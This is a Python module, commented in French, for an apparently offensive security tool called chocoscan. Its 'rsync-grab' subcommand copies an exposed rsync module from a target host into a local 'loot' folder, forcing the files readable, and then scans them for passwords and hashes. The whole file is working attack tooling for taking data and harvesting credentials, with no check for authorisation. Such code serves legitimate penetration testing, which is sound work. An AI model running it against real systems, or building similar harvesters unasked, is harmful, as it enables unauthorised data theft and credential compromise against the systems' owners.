"""
Outil intégré « chocoscan rsync-grab » : copie un module rsync dans loot/rsync/<module>/, puis y cherche les
mots de passe comme smb-grab (mêmes lignes [SECRET] et [HOTE], lues par parsers/gpp.py).
"""

from __future__ import annotations

import subprocess
import sys
from itertools import islice

from chocoscan import docsecrets, loot


def add_parsers(sub) -> None:
    p = sub.add_parser("rsync-grab", help="Copie un module rsync dans loot/ et y cherche des mots de passe")
    p.add_argument("--target", required=True, help="IP ou nom de la cible")
    p.add_argument("--port", type=int, default=873, help="port du démon rsync")
    p.add_argument("--module", required=True, help="module à copier (vu avec « rsync (modules exposés) »)")
    p.add_argument("--dir", required=True, dest="ws_dir", help="dossier du workspace")
    p.set_defaults(func=cmd_rsync_grab)


def command(target: str, port: int, module: str, dest) -> list[str]:
    # Ni liens (ils viseraient ta machine), ni périphériques, ni propriétaires : seulement les fichiers,
    # lisibles par toi quels que soient leurs droits sur la cible.
    return ["rsync", "-rtv", "--chmod=u+rwX", "--contimeout=20", "--timeout=120",
            f"rsync://{target}:{port}/{module}/", f"{dest}/"]


def cmd_rsync_grab(args) -> None:
    from chocoscan.webtools import load_workspace

    ws, state = load_workspace(args.ws_dir)
    module = args.module.strip().strip("/")
    if not module:
        sys.exit("Indique le module à copier : « rsync (modules exposés) » les liste.")
    root = loot.loot_dir(ws)
    dest = root / "rsync" / loot.safe_name(module)
    dest.mkdir(parents=True, exist_ok=True)
    try:
        code = subprocess.run(command(args.target, args.port, module, dest), stdin=subprocess.DEVNULL).returncode
    except FileNotFoundError:
        sys.exit("rsync n'est pas installé : sudo apt install rsync")

    files = list(islice(docsecrets.files_in(dest), docsecrets.MAX_FILES))
    print(f"\nTerminé : {len(files)} fichier(s) dans loot/rsync/{dest.name}/", flush=True)
    hosts: set[str] = set()
    hits = docsecrets.scan_path(root, files=files, hosts=hosts, domain=state.domain)
    if hits:
        print(f"[+] {len(hits)} mot(s) de passe ou hash(es) lu(s) dans les fichiers :", flush=True)
    docsecrets.report(hits, hosts)
    if code:
        sys.exit(f"rsync s'est arrêté avec le code {code}" + (" : copie incomplète." if files else "."))
